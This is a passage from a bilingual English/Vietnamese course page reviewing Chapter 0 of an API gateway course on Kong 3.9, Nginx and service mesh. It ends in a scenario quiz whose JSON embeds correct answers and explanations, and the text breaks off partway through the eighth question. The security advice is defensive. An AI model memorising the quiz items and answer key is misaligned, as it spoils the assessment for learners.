<div class="pitfall co-tieu-de"><p><strong>Trap — the two questions learners miss most often in Chapter 0.</strong> First, confusing <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> <em>inside</em> the container (needed so Docker port forwarding can reach the process) with writing <code>ports: ["8001:8001"]</code> on the host (which publishes the unauthenticated Kong OSS Admin API to the whole internet — always bind <code>127.0.0.1:8001:8001</code>). Second, assuming a Service Mesh like Istio replaces an API Gateway: a mesh governs East–West calls between internal services, whereas the gateway owns North–South API policies for external callers.</p></div>

<h3>Chapter 0 map at a glance</h3>
<p>Follow the five-step arc below — the eight quiz questions walk through this exact sequence:</p>
<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">0.8 · Front desk</span>
    <span class="lz-t">One door, zero business logic</span>
    <span class="lz-d">Check keys, limits, and logs once at the entrance; close backdoor ports on internal services.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.9 · Judgment</span>
    <span class="lz-t">When to skip a gateway</span>
    <span class="lz-d">Keep plain Nginx for a small monolith; add Kong when multiple services, client tiers, or safe canary rollouts demand it.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.1 · Four layers</span>
    <span class="lz-t">North–South vs. East–West</span>
    <span class="lz-d">Reverse proxy at the edge, load balancer across identical replicas, API gateway for multi-service policies, mesh inside the cluster.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.2 · Kong 3.9</span>
    <span class="lz-t">DB-less, Admin API &amp; decK</span>
    <span class="lz-d">Start DB-less in Git, keep Admin API on <code>127.0.0.1:8001</code>, avoid <code>localhost</code> inside Docker, and diff before sync.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.3 · Lab &amp; M0</span>
    <span class="lz-t">Trust nothing from clients</span>
    <span class="lz-d">Overwrite <code>x-consumer-id</code>, validate config before swapping live routes, and lock your Milestone 0 repo ready for Chapter 1.</span>
  </div>
</div>

<p>Once you score 7/8 or higher, head straight into <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">Lesson 1.1 — Services and routes</a> to master path, host, method, and header matching in depth.</p>

<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — DB-less and Declarative Configuration</span><span class="lc-sub">Official reference on KONG_DATABASE=off, read-only Admin API behavior, and atomic /config reloads.</span></span>
</a>
<a class="link-card" href="https://microservices.io/patterns/apigateway.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Microservices.io — Pattern: API Gateway / BFF</span><span class="lc-sub">Concise architectural trade-offs, benefits, and drawbacks of placing a gateway in front of multiple services.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">RFC 6585 — HTTP Status Code 429 Too Many Requests</span><span class="lc-sub">The standard specification defining 429 responses; responses may include Retry-After (a standard HTTP header defined in RFC 9110) used by gateway rate limiters.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 0 · Kiểm tra</span>
<h2>Kiểm tra Chương 0: tám tình huống thật trước khi đi sâu vào định tuyến</h2>
<p class="lead">Tám câu trắc nghiệm tình huống phủ trọn mọi bài học trong Chương 0, xếp đúng thứ tự từ lý do tồn tại của API Gateway (cổng vào API) tới cách chạy Kong 3.9 ở chế độ DB-less (không cơ sở dữ liệu) và khoá chặt cửa vào. Thời gian làm bài 12 phút — hãy suy luận theo tình huống thực tế thay vì đoán theo từ khoá.</p>

<div class="callout ok"><p>Mục tiêu đạt <strong>7/8</strong> trước khi bước sang <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">Bài 1.1 — Service và route</a>. Hai điểm dễ mất điểm nhất trong phỏng vấn lẫn khi vận hành thật: biết khi nào <em>không</em> nên gắn thêm gateway cho một monolith (ứng dụng nguyên khối) nhỏ, và không bao giờ để hở cổng service nội bộ hay Admin API (<code>:8001</code>) của Kong ra Internet công khai.</p></div>

<h3>Tự kiểm trước khi làm</h3>
<p>Đọc nhanh sáu gạch đầu dòng dưới đây trước khi bấm giờ. Dòng nào bạn thấy còn lơ mơ thì mở lại bài tương ứng xem 2 phút rồi hãy làm:</p>
<ul>
  <li>Tôi giải thích được API Gateway như quầy lễ tân bằng lời đời thường, nêu được vì sao không nhét logic nghiệp vụ vào gateway và thấy rõ hậu quả khi để hở cổng cửa sau của service nội bộ (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-8-bat-dau-tai-day">Bài 0.8</a>).</li>
  <li>Tôi phân biệt được khi nào một monolith nhỏ nên giữ Nginx thuần thay vì lắp thêm Kong, và hiểu vì sao triển khai canary (phát hành thử cho một phần nhỏ lưu lượng) luôn cần chốt tiêu chí quay lui trước khi bấm nút (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-9-bat-dau-khi-nao-can">Bài 0.9</a>).</li>
  <li>Tôi đặt được Reverse Proxy (proxy ngược), Load Balancer (cân bằng tải), API Gateway và Service Mesh (lưới dịch vụ như Istio/Linkerd) lên cùng một bản đồ Bắc–Nam / Đông–Tây, và giải thích được giới hạn của Nginx thuần sau IP NAT dùng chung (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-1-so-sanh">Bài 0.1</a>).</li>
  <li>Tôi chọn được giữa chế độ DB-less (<code>KONG_DATABASE=off</code>, <code>_format_version: "3.0"</code>) và Postgres trên <code>kong:3.9</code>, đồng thời đoán đúng chuyện gì xảy ra khi nạp một tệp cấu hình lỗi qua <code>POST /config</code> (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Bài 0.2</a>).</li>
  <li>Tôi nhận ra ngay bẫy <code>localhost</code> gây lỗi <code>502</code> trong Docker, biết khoá Admin API về <code>127.0.0.1:8001:8001</code> và nhớ chuỗi thao tác <code>decK</code> <code>validate</code> → <code>diff</code> → <code>sync</code> (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-2-cai-dat">Bài 0.2</a>).</li>
  <li>Tôi biết cách xoá header danh tính không đáng tin từ client như <code>x-consumer-id</code> rồi ghi đè từ consumer (người tiêu thụ API) đã xác thực trước khi chuyển xuống service phía sau (<a href="/courses/api-gateway/learn?lessonSlug=api-gateway-0-3-lab">Bài 0.3 Lab</a>).</li>
</ul>

<div class="pitfall co-tieu-de"><p><strong>Bẫy — hai câu người học Chương 0 hay chọn nhầm nhất.</strong> Thứ nhất, đánh đồng dòng <code>KONG_ADMIN_LISTEN=0.0.0.0:8001</code> <em>bên trong</em> container (cần thiết để Docker chuyển tiếp được cổng vào tiến trình) với dòng <code>ports: ["8001:8001"]</code> ở máy chủ thật (làm lộ toang Admin API không có xác thực của Kong OSS ra cả Internet — luôn phải khoá là <code>127.0.0.1:8001:8001</code>). Thứ hai, nghĩ rằng đã cài Service Mesh như Istio thì gỡ bỏ được API Gateway: mesh quản lý giao tiếp Đông–Tây giữa các service nội bộ, còn gateway giữ chính sách API chiều Bắc–Nam cho client từ bên ngoài gọi vào.</p></div>

<h3>Ôn nhanh mạch Chương 0</h3>
<p>Nhìn lại sợi chỉ xuyên suốt năm bài Chương 0 — tám câu kiểm tra sẽ đi lần lượt theo đúng năm chặng này:</p>
<div class="lz-flow">
  <div class="lz-step">
    <span class="lz-k">0.8 · Quầy lễ tân</span>
    <span class="lz-t">Một cửa, không nhét nghiệp vụ</span>
    <span class="lz-d">Kiểm vé, hạn mức và ghi sổ một lần ở cửa vào; khoá kín cổng sau của các service nội bộ.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.9 · Tỉnh táo chọn</span>
    <span class="lz-t">Biết khi nào KHÔNG cần</span>
    <span class="lz-d">Monolith nhỏ giữ Nginx thuần cho gọn; chỉ thêm Kong khi có nhiều service, nhiều gói khách hoặc cần canary quay lui nhanh.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.1 · Bốn tầng</span>
    <span class="lz-t">Bắc–Nam khác Đông–Tây</span>
    <span class="lz-d">Reverse proxy giữ biên, load balancer chia tải bản sao giống nhau, API gateway giữ luật API nhiều service, mesh bảo vệ nội bộ cụm.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.2 · Kong 3.9</span>
    <span class="lz-t">DB-less, Admin API &amp; decK</span>
    <span class="lz-d">Mặc định chạy DB-less lưu Git, khoá Admin API về <code>127.0.0.1:8001</code>, tránh <code>localhost</code> trong Docker và luôn <code>diff</code> trước khi <code>sync</code>.</span>
  </div>
  <div class="lz-step">
    <span class="lz-k">0.3 · Lab &amp; Mốc 0</span>
    <span class="lz-t">Không tin header từ client</span>
    <span class="lz-d">Ghi đè <code>x-consumer-id</code>, kiểm hợp lệ trước khi tráo cấu hình đang sống và chốt sẵn kho Git Mốc 0 cho Chương 1.</span>
  </div>
</div>

<p>Làm xong và đạt từ 7/8 trở lên, bạn sẵn sàng bước thẳng sang <a href="/courses/api-gateway/learn?lessonSlug=api-gateway-1-1-service-route">Bài 1.1 — Service và route</a> để đào sâu cơ chế khớp đường dẫn, tên miền, phương thức và thứ tự ưu tiên trên Kong.</p>

<a class="link-card" href="https://developer.konghq.com/gateway/db-less-mode/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Kong Gateway — Chế độ DB-less và cấu hình khai báo</span><span class="lc-sub">Tài liệu chính thức về KONG_DATABASE=off, hành vi Admin API chỉ đọc và nạp nguyên khối qua /config.</span></span>
</a>
<a class="link-card" href="https://microservices.io/patterns/apigateway.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Microservices.io — Mẫu thiết kế API Gateway / BFF</span><span class="lc-sub">Tổng hợp súc tích lợi ích, đánh đổi và ranh giới kiến trúc khi đặt gateway trước nhiều service.</span></span>
</a>
<a class="link-card" href="https://datatracker.ietf.org/doc/html/rfc6585" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">RFC 6585 — Mã trạng thái HTTP 429 Too Many Requests</span><span class="lc-sub">Chuẩn gốc định nghĩa mã 429; response có thể kèm Retry-After (header HTTP chuẩn, định nghĩa ở RFC 9110) mà tầng giới hạn lượt gọi của gateway trả về.</span></span>
</a>
</div>
`,
      quiz: {
        "timeLimitSeconds": 720,
        "questions": [
          {
            "question": "A student team runs Kong on :8000 in front of a Node.js room service (:3001) and a Spring Boot booking service (:8080) with API key checks and rate limiting enabled. In docker-compose.yml on their public VPS, they still keep ports: [\"8080:8080\"] on the booking service, and they add a custom gateway script that queries PostgreSQL directly to compute late-return fees. What are the two biggest flaws in this setup?|||Một nhóm sinh viên dựng Kong trên cổng :8000 đứng trước service phòng lab Node.js (:3001) và service đặt lịch Spring Boot (:8080) có bật kiểm API key và giới hạn lượt gọi. Trong docker-compose.yml trên VPS công khai, họ vẫn giữ ports: [\"8080:8080\"] cho service đặt lịch, đồng thời viết thêm script trên gateway truy vấn thẳng PostgreSQL để tính phí trả muộn. Hai lỗ hổng lớn nhất của thiết kế này là gì?",
            "options": [
              "Port 8080 conflicts with Kong Admin API on startup, and Kong OSS lacks support for forwarding HTTP traffic to Java Spring Boot backends in Docker|||Cổng 8080 bị đụng với cổng Admin API của Kong lúc khởi động, và Kong bản mã nguồn mở không hỗ trợ chuyển tiếp HTTP sang backend Spring Boot trong Docker",
              "Publishing 8080 only slows down TLS handshakes on the VPS, while computing late fees inside the gateway is recommended to save one extra network hop|||Mở cổng 8080 chỉ làm chậm bước bắt tay TLS trên VPS, còn tính phí trả muộn ngay trên gateway được khuyến khích vì tiết kiệm thêm một chặng mạng",
              "Callers can hit :8080 directly to bypass all gateway auth and rate limits, while DB queries in the gateway turn the front door into a fragile bottleneck|||Người gọi đánh thẳng :8080 sẽ vượt qua mọi bước kiểm vé và rate limit, còn truy vấn CSDL ngay trên gateway biến cửa vào thành nút cổ chai mong manh",
              "Kong cannot proxy both Node.js and Spring Boot under one domain, so each language stack requires its own dedicated gateway container and public port|||Kong không thể chuyển tiếp cho cả Node.js lẫn Spring Boot dưới cùng một tên miền, nên mỗi ngôn ngữ bắt buộc phải chạy sau một container gateway riêng"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is right: leaving an internal service port public creates a backdoor that completely skips gateway auth and rate limits, and stuffing domain logic or DB queries into the gateway slows every request and couples business rules to infrastructure. B is the most tempting trap: saving one hop is never worth turning the shared entry point into a hard-to-test bottleneck.|||C đúng: mở cổng service nội bộ ra ngoài tạo cửa sau cho phép gọi thẳng bỏ qua toàn bộ kiểm vé và rate limit ở gateway, còn nhét nghiệp vụ và truy vấn CSDL vào gateway làm chậm mọi request và bó chặt logic kinh doanh vào tầng hạ tầng. B là bẫy hấp dẫn nhất: tiết kiệm một chặng mạng không bao giờ xứng đáng với việc biến cửa vào dùng chung thành nút cổ chai khó kiểm thử."
          },
          {
            "question": "A production site like cuongthai.com runs on a single 6 GB RAM VPS with Cloudflare -> Nginx -> one Express backend + Next.js + PostgreSQL + Redis, maintained by one developer with no external API customer plans. Before an internship interview, someone proposes adding Kong + a dedicated Kong Postgres container behind Nginx \"to make the architecture look enterprise-ready\". What is the sound engineering call?|||Một web thật như cuongthai.com chạy trên một VPS 6 GB RAM theo luồng Cloudflare -> Nginx -> một backend Express + Next.js + PostgreSQL + Redis, do một người vận hành và không bán API theo gói cho bên ngoài. Trước buổi phỏng vấn thực tập, có người khuyên lắp thêm Kong cùng một container Postgres riêng cho Kong sau Nginx \"để sơ đồ nhìn chuẩn doanh nghiệp\". Đánh giá kỹ thuật nào là đúng?",
            "options": [
              "Skip Kong for now: plain Nginx already fits a small monolith, while Kong + Postgres wastes scarce VPS RAM and adds a failure point for no real gain|||Chưa cần lắp Kong: Nginx thuần đã đủ cho một monolith nhỏ, còn thêm Kong + Postgres chỉ tốn thêm RAM trên VPS và thêm điểm hỏng mà không giải bài toán nào",
              "Add Kong immediately: every Express backend serving production HTTPS users needs a dedicated API Gateway layer in front of Nginx to handle JSON traffic safely|||Nên lắp Kong ngay: mọi backend Express phục vụ người dùng thật qua HTTPS đều cần thêm một tầng API Gateway trước Nginx để xử lý lưu lượng JSON an toàn",
              "Replace Nginx with Kong + Postgres right away because plain Nginx cannot route requests to both Next.js and Express containers running on the same VPS|||Thay ngay Nginx bằng Kong + Postgres vì Nginx thuần không thể định tuyến đồng thời cho cả container Next.js lẫn Express chạy chung trên một VPS",
              "Add Kong solely so it can cache Next.js HTML pages and replace Cloudflare DNS proxy rules, which lowers total memory usage across the 6 GB VPS|||Lắp Kong để cache các trang HTML của Next.js và thay thế lớp proxy DNS của Cloudflare, nhờ đó giảm tổng lượng RAM tiêu thụ trên VPS 6 GB"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is right: this is classic Resume-Driven Development — adding a gateway before you have multiple services, diverse client needs, or per-consumer API plans only increases RAM overhead (critical on a 6 GB VPS) and operational risk. C is the most tempting wrong option: plain Nginx easily routes paths to both Next.js and Express with reverse proxy rules.|||A đúng: đây là bẫy kinh điển \"làm theo CV\" (Resume-Driven Development) — lắp gateway khi chưa có nhiều service, nhiều nhóm client khác nhau hay bán API theo gói chỉ tốn thêm RAM (rất căng trên VPS 6 GB) và thêm tầng dễ hỏng. C là phương án dễ nhầm nhất: Nginx thuần định tuyến cho cả Next.js lẫn Express hoàn toàn gọn nhẹ."
          },
          {
            "question": "Your team rolls out booking-service v2 on Kong OSS (kong:3.9) by setting upstream target weights to 90 (v1) and 10 (v2) for a 10% canary. Five minutes later, v2 starts returning spikes of 5xx errors, yet the team argues for 15 minutes over whether it is bad enough to roll back while real users keep failing. What was missing from the release process, and how do you roll back on Kong OSS?|||Đội bạn phát hành bản v2 của service đặt lịch trên Kong OSS (kong:3.9) bằng cách đặt trọng số (weight) 90 cho v1 và 10 cho v2 trong upstream (canary 10%). Năm phút sau, v2 tăng vọt lỗi 5xx nhưng cả nhóm tranh cãi suốt 15 phút xem đã cần quay lui chưa trong lúc người dùng thật vẫn dính lỗi. Quy trình phát hành đã thiếu gì, và cách quay lui đúng trên Kong OSS là gì?",
            "options": [
              "They forgot to enable Kong OSS built-in canary plugin beforehand; rolling back requires deleting the entire upstream block and restarting the database|||Họ quên bật plugin canary tích hợp sẵn trong Kong OSS từ trước; muốn quay lui phải xoá toàn bộ khối upstream rồi khởi động lại cơ sở dữ liệu",
              "They should raise v2 target weight to 50% for another 15 minutes first so monitoring graphs collect enough 5xx samples before deciding on a rollback|||Họ nên tăng trọng số v2 lên 50% thêm 15 phút trước để biểu đồ giám sát thu đủ mẫu lỗi 5xx rồi mới đưa ra quyết định quay lui",
              "Canary rollouts cannot be reversed from the gateway layer; the team must rebuild, push, and redeploy the v1 Docker image before 5xx errors stop|||Phát hành canary không thể đảo ngược ngay tại tầng gateway; cả đội phải build lại, đẩy ảnh và deploy lại container v1 thì lỗi 5xx mới dừng",
              "They had no written numeric rollback criteria beforehand; on Kong OSS, set v2 weight to 0 (100% back to v1) via Git gateway config first, then debug|||Họ chưa chốt sẵn ngưỡng quay lui bằng con số cụ thể; trên Kong OSS hãy đưa weight của v2 về 0 (100% về v1) qua cấu hình trong Git trước rồi mới gỡ lỗi"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is right: safe canary rollouts define clear numeric rollback triggers before shifting traffic, and on Kong OSS (where the paid canary plugin is unavailable) shifting target weight to 0 returns 100% of traffic to v1 immediately. A is the most tempting wrong option because learners forget the dedicated canary plugin is paid-only while OSS uses upstream target weights.|||D đúng: canary an toàn phải chốt sẵn con số ngưỡng quay lui trước khi bấm nút, và trên Kong OSS (không có plugin canary bản trả phí) bạn chỉ cần đưa weight của v2 về 0 để trả 100% lưu lượng về v1 ngay lập tức. A là bẫy dễ nhầm nhất vì nhiều người quên rằng plugin canary thuộc bản trả phí còn bản OSS dùng weight của target trong upstream."
          },
          {
            "question": "In an architecture review for a 25-microservice platform already running Istio (Service Mesh with sidecar proxies), a teammate suggests: \"Since Istio is already installed, let's remove the API Gateway and have Istio enforce Free/Pro partner API keys and per-consumer quotas.\" What is the most accurate response?|||Trong buổi review kiến trúc cho hệ thống 25 microservice đã cài Istio (Service Mesh với sidecar proxy), một đồng nghiệp đề xuất: \"Đã có Istio rồi thì gỡ API Gateway đi cho gọn, để Istio quản luôn API key gói Free/Pro và hạn mức theo từng đối tác ngoài.\" Phản hồi nào chính xác nhất?",
            "options": [
              "Agree: Istio sidecars sit directly at the public internet edge and ship with built-in API key management, partner tiers, and per-consumer quota billing|||Đồng ý: các sidecar của Istio đứng trực tiếp ở rìa Internet công khai và có sẵn quản lý API key, phân gói đối tác và hạn mức theo từng consumer",
              "Disagree: Service Mesh governs East–West internal traffic (mTLS, workload identity, retries), while API Gateway owns North–South edge API policies|||Không đồng ý: Service Mesh lo lưu lượng Đông–Tây nội bộ (mTLS, danh tính workload, retry), còn API Gateway giữ chính sách API chiều Bắc–Nam ở biên",
              "Disagree only because Istio sidecar proxies run exclusively beside Java Spring Boot pods and cannot intercept HTTP calls from Node.js containers|||Không đồng ý chỉ vì sidecar proxy của Istio chỉ chạy kèm được với pod Spring Boot Java và không chặn được lời gọi HTTP từ container Node.js",
              "Agree, as long as you disable internal mTLS encryption across the cluster so sidecars keep enough spare CPU to check partner API keys at the edge|||Đồng ý, miễn là bạn tắt mã hoá mTLS nội bộ trong toàn cụm để các sidecar còn dư CPU kiểm tra API key của đối tác ở cửa ngoài"
            ],
            "correctIndex": 1,
            "points": 1,
            "explanation": "B is right: API Gateway and Service Mesh solve different directions of traffic — North–South edge API governance vs. East–West internal communication — so they complement each other at scale rather than replacing one another. A is the most tempting wrong answer because both use proxies, making it easy to blur edge API management with internal mesh traffic.|||B đúng: API Gateway và Service Mesh giải quyết hai chiều lưu lượng khác nhau — quản trị API biên chiều Bắc–Nam so với giao tiếp nội bộ chiều Đông–Tây — nên ở quy mô lớn chúng bổ trợ cho nhau chứ không thay thế nhau. A là phương án dễ nhầm nhất vì cả hai đều là proxy nên rất dễ đánh đồng quản trị API biên với lưới nội bộ."
          },
          {
            "question": "Your public API offers a Free tier (60 req/min) and a Pro tier (600 req/min). Both Free and Pro users inside the same university campus reach your server through one shared NAT public IP address. If you rely solely on plain Nginx rate limiting keyed by $binary_remote_addr, what goes wrong — and how does an API Gateway fix it?|||API công khai của bạn có gói Free (60 lượt/phút) và gói Pro (600 lượt/phút). Cả người dùng Free lẫn Pro trong cùng một khuôn viên đại học đều đi ra Internet qua chung một địa chỉ IP NAT công khai. Nếu bạn chỉ dùng giới hạn lượt gọi theo $binary_remote_addr trên Nginx thuần, sự cố gì sẽ xảy ra — và API Gateway giải quyết ra sao?",
            "options": [
              "All campus callers share one IP bucket, so heavy Free traffic triggers 429 for Pro users; a gateway identifies each consumer by API key/JWT per plan|||Cả trường dùng chung một xô IP nên người dùng Free spam làm khách Pro dính 429 oan; gateway nhận diện từng consumer qua API key/JWT để đếm riêng theo gói",
              "Plain Nginx drops every request carrying an Authorization or apikey header behind NAT, while an API Gateway forwards them without inspecting headers|||Nginx thuần tự đánh rớt mọi request có header Authorization hoặc apikey đi qua NAT, còn API Gateway chuyển tiếp mà không cần đọc các header HTTP này",
              "Plain Nginx cannot return HTTP status 429 at all under load, so it keeps replying 200 OK even when requests far exceed the configured per-minute quota|||Nginx thuần không thể trả mã HTTP 429 khi chịu tải nên vẫn trả 200 OK ngay cả khi lượng gọi vượt xa hạn mức mỗi phút đã cấu hình",
              "An API Gateway replaces the campus NAT router with unique public IP addresses for every student so Nginx can keep counting requests strictly by IP|||API Gateway thay bộ định tuyến NAT của trường bằng IP công khai riêng cho từng sinh viên để Nginx tiếp tục đếm request thuần theo địa chỉ IP"
            ],
            "correctIndex": 0,
            "points": 1,
            "explanation": "A is right: IP-based limiting cannot distinguish callers sharing a corporate or campus NAT IP, causing collateral 429 denials for Pro customers; gateways solve this by authenticating consumers and scoping quotas per consumer/plan. C is the most tempting wrong option: Nginx can return 429 (via limit_req_status 429), its real limitation here is lacking built-in consumer/tier identity management.|||A đúng: đếm theo IP không phân biệt được nhiều người ngồi sau chung IP NAT của trường hay công ty, khiến khách Pro bị chặn 429 oan vì người dùng Free; gateway giải quyết bằng cách nhận diện từng consumer và áp hạn mức theo gói. C là phương án dễ chọn nhầm nhất: Nginx hoàn toàn trả được mã 429, giới hạn thật sự của nó ở đây là thiếu lớp quản lý danh tính consumer và gói cước tích hợp sẵn."
          },
          {
            "question": "You start kong:3.9 in DB-less mode (KONG_DATABASE=off, declarative kong.yml with _format_version: \"3.0\"). First you run curl -X POST http://127.0.0.1:8001/services -d name=rooms -d url=http://rooms:3001. Next, you accidentally edit kong.yml with an invalid syntax error and push it to POST http://127.0.0.1:8001/config. What happens at each step?|||Bạn khởi chạy kong:3.9 ở chế độ DB-less (KONG_DATABASE=off, nạp tệp khai báo kong.yml có _format_version: \"3.0\"). Trước tiên bạn chạy curl -X POST http://127.0.0.1:8001/services -d name=rooms -d url=http://rooms:3001. Tiếp theo bạn vô tình sửa sai cú pháp trong kong.yml rồi đẩy lên POST http://127.0.0.1:8001/config. Điều gì xảy ra ở từng bước?",
            "options": [
              "POST /services succeeds and writes the new service back into kong.yml on disk, while the broken POST /config wipes all routes and returns 503 globally|||POST /services thành công và tự ghi ngược service mới vào tệp kong.yml trên đĩa, còn POST /config lỗi sẽ xoá sạch mọi route và trả 503 toàn hệ thống",
              "Both requests succeed with 201 Created, and Kong skips only the broken lines in kong.yml while partially applying the rest of the valid routes|||Cả hai lệnh đều trả 201 Created, và Kong chỉ bỏ qua các dòng lỗi cú pháp trong kong.yml rồi nạp một phần các route hợp lệ còn lại",
              "POST /services fails (405) since DB-less Admin API is read-only for single writes; the broken POST /config fails (400) while keeping live routes up|||POST /services bị từ chối (405) vì Admin API bản DB-less không cho ghi lẻ; POST /config lỗi bị từ chối nguyên khối (400) và giữ nguyên tuyến đang sống",
              "POST /services causes Kong to spin up an embedded Postgres instance automatically, and POST /config restarts the entire gateway container to reload|||POST /services khiến Kong tự khởi chạy một bản Postgres nhúng trong bộ nhớ, còn POST /config tự khởi động lại cả container gateway để nạp lại"
            ],
            "correctIndex": 2,
            "points": 1,
            "explanation": "C is right: in DB-less mode, Admin API refuses individual write endpoints (405) and only accepts whole-file reloads at POST /config; if the payload fails validation, Kong rejects the entire reload (400) without dropping the working in-memory config. B is the most tempting wrong option because partial loading sounds forgiving, yet partial state in a gateway is dangerous — atomic all-or-nothing validation protects live traffic.|||C đúng: ở chế độ DB-less, Admin API từ chối các endpoint ghi lẻ (405) và chỉ nhận nạp trọn tệp qua POST /config; nếu tệp nạp lên lỗi, Kong từ chối nguyên khối (400) mà không làm rơi cấu hình hợp lệ đang chạy trong bộ nhớ. B là bẫy dễ nhầm nhất vì nghe có vẻ \"dễ chịu\", nhưng nạp dở dang trên gateway cực kỳ nguy hiểm — kiểm nguyên khối được cả hoặc bỏ cả mới giữ an toàn cho lưu lượng đang sống."
          },
          {
            "question": "Inspect two snippets prepared for running kong:3.9 via Docker Compose on a VPS with a public IP: (1) docker-compose.yml sets KONG_ADMIN_LISTEN: \"0.0.0.0:8001\" and ports: [\"8000:8000\", \"8001:8001\"]; (2) kong.yml sets url: http://localhost:3001 for an Express service running in a sibling Compose container named rooms. What two problems occur immediately?|||Đọc hai đoạn cấu hình chuẩn bị chạy kong:3.9 bằng Docker Compose trên một VPS có IP công khai: (1) docker-compose.yml đặt KONG_ADMIN_LISTEN: \"0.0.0.0:8001\" và ports: [\"8000:8000\", \"8001:8001\"]; (2) kong.yml đặt url: http://localhost:3001 cho một service Express đang chạy ở container cùng mạng Compose tên là rooms. Hai sự cố nào xảy ra ngay lập tức?",
            "options": [
              "Port 8000 rejects all external HTTP calls because Kong allows HTTPS on 8443 only, and the rooms container cannot share a Docker network with Kong|||Cổng 8000 từ chối mọi kết nối HTTP bên ngoài vì Kong chỉ cho phép HTTPS trên 8443, còn container rooms không thể chung mạng Docker với Kong",
              "KONG_ADMIN_LISTEN=0.0.0.0:8001 crashes Kong at startup in DB-less mode, whereas http://localhost:3001 works fine since containers share one localhost|||KONG_ADMIN_LISTEN=0.0.0.0:8001 làm Kong sập lúc khởi động ở chế độ DB-less, còn http://localhost:3001 chạy tốt vì các container dùng chung localhost",
              "Only Kong Manager (:8002) fails to connect on the browser, while port 8001 stays locked down by the built-in Admin RBAC included in kong:3.9 OSS|||Chỉ giao diện Kong Manager (:8002) không tải được trên trình duyệt, còn cổng 8001 vẫn an toàn nhờ Admin RBAC tích hợp sẵn trong bản OSS kong:3.9",
              "Calls to rooms fail with 502 (localhost inside Kong is Kong itself — use http://rooms:3001), and 8001:8001 exposes unauthenticated Admin API publicly|||Gọi tới rooms dính 502 (localhost trong Kong là chính Kong — phải dùng http://rooms:3001), và 8001:8001 phơi Admin API không xác thực ra Internet"
            ],
            "correctIndex": 3,
            "points": 1,
            "explanation": "D is right: inside a container, localhost is the container's own loopback (causing 502 unless you call the sibling Compose service by name, http://rooms:3001), and mapping 8001:8001 without 127.0.0.1 exposes Admin API publicly on kong:3.9 OSS which has no built-in Admin RBAC. C is the most tempting trap: Admin RBAC is a paid Enterprise feature, not included in OSS kong:3.9.|||D đúng: bên trong container, localhost là chính container Kong (gây 502 nếu không gọi theo tên service Compose http://rooms:3001), và ánh xạ 8001:8001 không gắn 127.0.0.1 sẽ phơi Admin API ra toàn Internet trong khi bản OSS kong:3.9 không có sẵn RBAC cho Admin API. C là phương án dễ nhầm nhất: Admin RBAC thuộc bản trả phí, không có sẵn trên ảnh OSS kong:3.9."
          },
          {
            "question": "In the Chapter 0 Lab, a caller sends a valid Free-tier API key (consumer student-free) to the gateway, but injects an extra HTTP header x-consumer-id: admin-vip in their curl command. The gateway verifies the API key and then forwards req.headers untouched to the internal booking service. What goes wrong, and what is the proper gateway fix?|||Trong Lab Chương 0, một người gọi gửi kèm API key hợp lệ của gói Free (thuộc consumer student-free) tới gateway, nhưng cố tình chèn thêm header HTTP x-consumer-id: admin-vip trong lệnh curl. Gateway kiểm tra xong API key rồi chuyển tiếp nguyên vẹn req.headers xuống service đặt lịch nội bộ. Chuyện gì xảy ra, và cách vá đúng ở tầng gateway là gì?",
            "options": [
              "Nothing goes wrong because curl and browsers automatically strip any custom x- headers over HTTP/1.1 whenever the caller lacks a signed JWT token|||Không có gì xảy ra vì curl và trình duyệt tự động xoá mọi header tuỳ biến bắt đầu bằng x- qua HTTP/1.1 nếu người gọi không có chữ ký JWT",
              "The service trusts the spoofed header as admin-vip; the gateway must strip client identity headers, overwrite x-consumer-id, and block direct ports|||Service nội bộ tin nhầm header giả là admin-vip; gateway phải xoá header danh tính từ client, ghi đè x-consumer-id chuẩn và khoá cổng nội bộ",
              "The gateway merges both identities into student-free,admin-vip and automatically returns 401 Unauthorized without needing extra sanitization code|||Gateway tự gộp hai danh tính thành student-free,admin-vip rồi tự động trả 401 Unauthorized về client mà không cần viết thêm mã làm sạch",
              "The clean fix is to disable API key verification at the gateway and let each internal backend service trust whichever x-consumer-id header arrives first|||Cách vá gọn nhất là tắt kiểm API key ở gateway và để từng service nội bộ tự tin theo giá trị x-consumer-id nào xuất hiện trước trong request"
            ],
            "correctIndex": 1,
            "points": 1,
